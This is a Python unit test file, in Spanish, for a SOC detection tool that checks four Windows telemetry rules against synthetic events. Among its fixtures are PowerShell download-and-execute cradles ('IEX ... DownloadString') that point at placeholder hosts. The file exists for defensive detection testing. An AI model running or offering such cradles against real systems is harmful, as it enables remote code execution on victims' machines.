# SPDX-License-Identifier: Apache-2.0
"""Pruebas de la v0.6: telemetría avanzada de Windows por PowerShell.

Reglas nuevas mapeadas a la Cyber Kill Chain:
  R21 proceso con descarga/ejecución en memoria · R22 PowerShell ofuscado ·
  R23 cuenta nueva o elevación a admin · R24 defensa desactivada.
Se prueba la LÓGICA de detección con eventos sintéticos (sin ejecutar PowerShell)
y que la demostración incluye las reglas nuevas.
"""
import unittest
from datetime import datetime, timezone

from vigia_soc.model import normalize, KINDS
from vigia_soc.detection import detect
from vigia_soc.demo import generate

AHORA = datetime.now(timezone.utc).isoformat(timespec='seconds')


def _ev(kind, **extras):
    base = {'timestamp': AHORA, 'kind': kind, 'source': 'windows', 'host': 'PC'}
    base.update(extras)
    return normalize(base)


def _reglas(eventos):
    return {a['rule_id'] for a in detect(eventos, iocs={'ips': set(), 'hashes': set()})}


class TiposNuevos(unittest.TestCase):
    def test_kinds_registrados(self):
        for k in ('powershell_script', 'account_change', 'defense_status'):
            self.assertIn(k, KINDS)
            self.assertEqual(_ev(k, details={})['kind'], k)


class R21Procesos(unittest.TestCase):
    def test_descarga_en_memoria_dispara_R21(self):
        ev = _ev('process_start', process='C:\\Windows\\System32\\cmd.exe',
                 details={'pid': 10, 'cmdline': "powershell IEX(New-Object Net.WebClient).DownloadString('http://x/y')"})
        self.assertIn('R21', _reglas([ev]))

    def test_proceso_normal_no_dispara(self):
        ev = _ev('process_start', process='C:\\Windows\\explorer.exe',
                 details={'pid': 11, 'cmdline': 'C:\\Windows\\explorer.exe'})
        self.assertNotIn('R21', _reglas([ev]))


class R22PowerShell(unittest.TestCase):
    def test_ofuscado_dispara_R22(self):
        ev = _ev('powershell_script', process='powershell.exe',
                 details={'ps_event': 4104, 'texto': "IEX (New-Object Net.WebClient).DownloadString('http://x')"})
        self.assertIn('R22', _reglas([ev]))

    def test_script_normal_no_dispara(self):
        ev = _ev('powershell_script', process='powershell.exe',
                 details={'ps_event': 4104, 'texto': 'Get-Process | Sort-Object CPU'})
        self.assertNotIn('R22', _reglas([ev]))


class R23Cuentas(unittest.TestCase):
    def test_usuario_creado_dispara_R23(self):
        ev = _ev('account_change', user='soporte_tmp', details={'ev': 4720, 'accion': 'usuario_creado'})
        self.assertIn('R23', _reglas([ev]))

    def test_agregado_a_administradores_dispara_R23(self):
        ev = _ev('account_change', user='soporte_tmp',
                 details={'ev': 4732, 'accion': 'agregado_a_grupo', 'grupo': 'Administradores'})
        self.assertIn('R23', _reglas([ev]))

    def test_agregado_a_grupo_normal_no_dispara(self):
        ev = _ev('account_change', user='juan',
                 details={'ev': 4732, 'accion': 'agregado_a_grupo', 'grupo': 'Usuarios'})
        self.assertNotIn('R23', _reglas([ev]))


class R24Defensa(unittest.TestCase):
    def test_defensa_desactivada_dispara_R24(self):
        ev = _ev('defense_status', details={'desactivado': True, 'que': 'firewall (perfil Dominio)'})
        self.assertIn('R24', _reglas([ev]))

    def test_defensa_activa_no_dispara(self):
        ev = _ev('defense_status', details={'desactivado': False, 'que': 'ninguna (antivirus y firewall activos)'})
        self.assertNotIn('R24', _reglas([ev]))


class DemoIncluyeV06(unittest.TestCase):
    def test_demo_muestra_reglas_nuevas(self):
        reglas = {a['rule_id'] for a in detect(generate())}
        for r in ('R21', 'R22', 'R23', 'R24'):
            self.assertIn(r, reglas, f'la demostración debería incluir {r}')


if __name__ == '__main__':
    unittest.main()
